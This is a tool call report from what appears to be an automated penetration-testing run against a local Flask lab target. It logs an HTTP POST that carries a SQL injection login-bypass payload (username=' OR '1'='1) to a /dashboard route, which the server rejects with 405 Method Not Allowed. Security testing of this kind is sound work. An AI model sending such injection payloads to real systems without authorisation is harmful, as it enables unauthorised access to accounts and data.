# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-14
- **Identifier**: force_traceback_leak_routes_v1
- **Call ID**: 3KUpXDfQqUywl3dEOIaHMuNJSxG

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
base-url: ""
headers: |-
    Accept: text/html
    Content-Type: application/x-www-form-urlencoded
https: auto
method: POST
post-params: username=' OR '1'='1'&password=test
redirect-times: 0
show-request: "yes"
timeout: 10
url: http://127.0.0.1:32788/dashboard
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:32788/dashboard)
[info] request packet (315 bytes):
POST /dashboard HTTP/1.1
Host: 127.0.0.1:32788
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Accept: text/html
Content-Type: application/x-www-form-urlencoded
Content-Length: 47

username=%27+OR+%271%27%3D%271%27&password=test
[info] remote 127.0.0.1:32788 is open
[info] dns: 153ns, connect: 179.73µs, server: 4.198368ms, total: 15.668539ms
[info] response: HTTP/1.1 405 METHOD NOT ALLOWED (body size: 153)
[info] request packet [size:315] saved to /home/djx/yakit-projects/temp/http-request-951048767.txt
[info] response packet [size:434] saved to /home/djx/yakit-projects/temp/http-response-1792093676.txt
[info] response packet (434 bytes):
HTTP/1.1 405 METHOD NOT ALLOWED
Server: Werkzeug/3.1.8 Python/3.9.25
Date: Mon, 07 Dec 2026 08:47:19 GMT
Content-Type: text/html; charset=utf-8
Allow: OPTIONS, GET, HEAD
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Connection: close
Content-Length: 153

<!doctype html>
<html lang=en>
<title>405 Method Not Allowed</title>
<h1>Method Not Allowed</h1>
<p>The method is not allowed for the requested URL.</p>

``````````

## STDERR

(empty)
